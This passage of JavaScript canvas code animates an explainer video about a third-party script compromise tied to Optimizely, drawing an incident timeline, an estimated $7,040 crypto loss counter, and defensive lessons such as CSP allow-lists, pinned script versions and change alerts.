        ctx.fillStyle = C.red; ctx.shadowColor = C.redGlow; ctx.shadowBlur = 16; ctx.fillRect(X(h1), Y - 7, X(he) - X(h1), 14); ctx.shadowBlur = 0;
        dot(X(h1), Y, 12, C.red); txt("04:21 first seen", X(h1), Y - 40, F.mono(500, 22), C.red, "left");
        if (k >= 1) { dot(X(h2), Y, 12, C.ok); txt("23:11 all cleaned", X(h2), Y + 100, F.mono(500, 22), C.ok, "right"); }
        ctx.restore();
      }
      const st = seg(t, Q.fixed - 0.05, Q.fixed + 0.3);
      if (st > 0) { stamp("FIXED · CODE REMOVED", 540, 690, C.ok, st, -0.06, 46); txt("Optimizely says", 540, 790, F.mono(400, 22), C.t3, "center", clamp(st)); }
      const m = pop(t, Q.seven - 0.25, 0.4);
      if (m > 0) {
        ctx.save(); ctx.globalAlpha = clamp(m);
        panel(140, 860, 800, 330, 32, 2, 1, C.acc);
        const v = Math.round(7040 * expOut(seg(t, Q.seven - 0.25, Q.seven + 0.9)));
        glowText("$" + v.toLocaleString("en-US"), 540, 1020, F.num(120), C.acc, C.accGlow, 1);
        txt("crypto received by attacker wallets", 540, 1090, F.mono(400, 24), C.t2, "center");
        txt("by 19:25 UTC · researcher estimate", 540, 1140, F.mono(400, 22), C.t3, "center");
        ctx.restore();
        // marker on timeline
        dot(X(19 + 25 / 60), Y, 10, C.acc, C.accGlow);
        txt("19:25", X(19 + 25 / 60), Y - 40, F.mono(500, 22), C.acc, "center", clamp(m));
      }
      SRC("REPORT URI · POKERSTRATEGY · ABC NEWS · SOPHOS", 540, 1262, seg(t, Q.fixed, Q.fixed + 0.4), "center");
    },
    // 11: lesson — third-party scripts run with your site's power; lock down, watch for changes
    11(t, S) {
      const pg = pop(t, S.t0 + 0.1, 0.4);
      if (pg > 0) {
        ctx.save(); ctx.globalAlpha = clamp(pg);
        panel(140, 230, 800, 560, 32, 2, 1, t > Q.cashier ? C.acc : null);
        win(140, 230, 800, 560, "rgba(255,255,255,0.15)", "rgba(0,0,0,0)");
        label("cashier page · example", 540, 340, C.t2, 1, "center");
        txt("Deposit", 540, 420, F.ui(700, 48), C.t1, "center");
        rr(300, 450, 480, 80, 40); ctx.fillStyle = C.acc; ctx.fill(); txt("PAY", 540, 503, F.ui(700, 32), "#1a0c02", "center");
        const S3 = ["analytics.js", "testing.js", "chat.js"];
        S3.forEach((s, i) => {
          const p = pop(t, Q.third + i * 0.12, 0.3); if (p <= 0) return;
          const x = 180 + i * 250, y = 580, hot = t > Q.power;
          ctx.save(); ctx.globalAlpha *= clamp(p);
          rr(x, y, 220, 80, 16); ctx.fillStyle = hot ? C.redDim : C.s3; ctx.fill(); ctx.strokeStyle = hot ? C.red : C.border; ctx.lineWidth = 2; ctx.stroke();
          txt(s, x + 110, y + 50, F.mono(500, 24), C.t1, "center");
          if (hot) txt("full page access", x + 110, y + 112, F.mono(400, 18), C.red, "center");
          ctx.restore();
        });
        ctx.restore();
      }
      const rows = [["lock", "Allow-list scripts (CSP)", Q.lock], ["key", "Pin or self-host versions", Q.lock + 0.35], ["eye", "Alert on any change", Q.changes - 0.1]];
      rows.forEach(([ic, s, at], i) => {
        const p = pop(t, at, 0.35); if (p <= 0) return;
        const y = 850 + i * 120;
        ctx.save(); ctx.globalAlpha = clamp(p); ctx.translate(lerp(40, 0, p), 0);
        rr(140, y, 800, 100, 24); ctx.fillStyle = C.s2; ctx.fill(); ctx.strokeStyle = "rgba(95,191,139,0.5)"; ctx.lineWidth = 2; ctx.stroke();
        if (ic === "eye") icon4("eye", 210, y + 50, 0.5, C.ok); else icon(ic, 210, y + 54, 0.75, C.ok);
        txt(s, 280, y + 62, F.ui(600, 36), C.t1);
        ctx.restore();
      });
      label("general web-security practice", 540, 1250, C.t3, pop(t, Q.lock, 0.4), "center");
    }
  };
  function scrambleId(id, k) { let o = ""; for (let i = 0; i < id.length; i++) o += i < 3 || k >= (i + 1) / id.length ? id[i] : "0123456789ABCDEF"[Math.floor(rnd(i * 5 + Math.floor(k * 30)) * 16)]; return o; }

  function render(time) {
    const t = clamp(time, 0, DUR);
    ctx.save();
    bg();
    let k = 0;
    for (const s of SCN) if (t >= sceneStart(s)) k = s;
    scenes[k](t, { t0: sceneStart(k), t1: sceneEnd(k) });
    strip(t, k);
    drawPresenter(t);
    captions(t);
    vignette();
    const off = seg(t, DUR - 0.5, DUR);
    if (off > 0) { ctx.fillStyle = `rgba(0,0,0,${off})`; ctx.fillRect(0, 0, W, H); }
    ctx.restore();
  }
  window.render = render;

  // ---------- preview driver ----------
  const q = new URLSearchParams(location.search);
  const hud = document.getElementById("hud");
  const fontsReady = (document.fonts && document.fonts.ready) || Promise.resolve();
  Promise.all([fontsReady, new Promise((r) => { const chk = () => (presenter ? r() : setTimeout(chk, 30)); chk(); })]).then(() => {
    window.READY = true;
    if (q.has("t")) { render(parseFloat(q.get("t"))); return; }
    if (q.has("still")) return;
    const start = performance.now();
    const loop = () => { const tt = ((performance.now() - start) / 1000) % DUR; render(tt); if (hud) hud.textContent = tt.toFixed(1) + " / " + DUR.toFixed(1) + "s"; requestAnimationFrame(loop); };
    loop();
  });
})();
